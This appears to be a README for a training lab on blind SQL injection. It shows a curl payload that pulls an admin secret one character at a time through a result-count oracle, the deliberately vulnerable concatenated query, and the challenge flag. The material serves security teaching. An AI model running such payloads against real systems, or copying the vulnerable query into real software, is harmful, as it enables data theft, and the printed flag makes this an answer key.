# SQL Injection (Blind) — Hard

**Category:** 06-injection
**Flag:** `FLAG{sqli_blind_hard_ok}`

## Objective

`/check` now pads every response to a fixed ~200ms — the timing
channel from medium is genuinely closed on that endpoint. A separate
autocomplete-style endpoint, never touched by that fix, leaks the same
kind of boolean a different way: through a result COUNT.

## Run

```bash
./run.sh   # port 14103
```

## Curl

```bash
# count=2 (all rows match) if TRUE, count=0 if FALSE
curl -s -G http://localhost:14103/api/users/search \
  --data-urlencode "prefix=zzz' OR (SELECT substr(secret,1,1) FROM users WHERE username='admin')='F' -- "
```

## The Bug

```js
const query = `SELECT username FROM users WHERE username LIKE '${prefix}%'`;  // 🚨 raw concatenation
res.json({ count });   // the ROW COUNT is a boolean oracle in disguise
```

`OR (your condition)` makes every row satisfy the WHERE clause when
the condition is true (count = total rows) and leaves the clause
unchanged when false (count = 0, since `zzz` matches nothing). Same
character-by-character extraction as the earlier tiers — just read
from `count` instead of a body field or a stopwatch. Fixing the
endpoint everyone thought of first doesn't fix the injection; it just
moves the oracle.
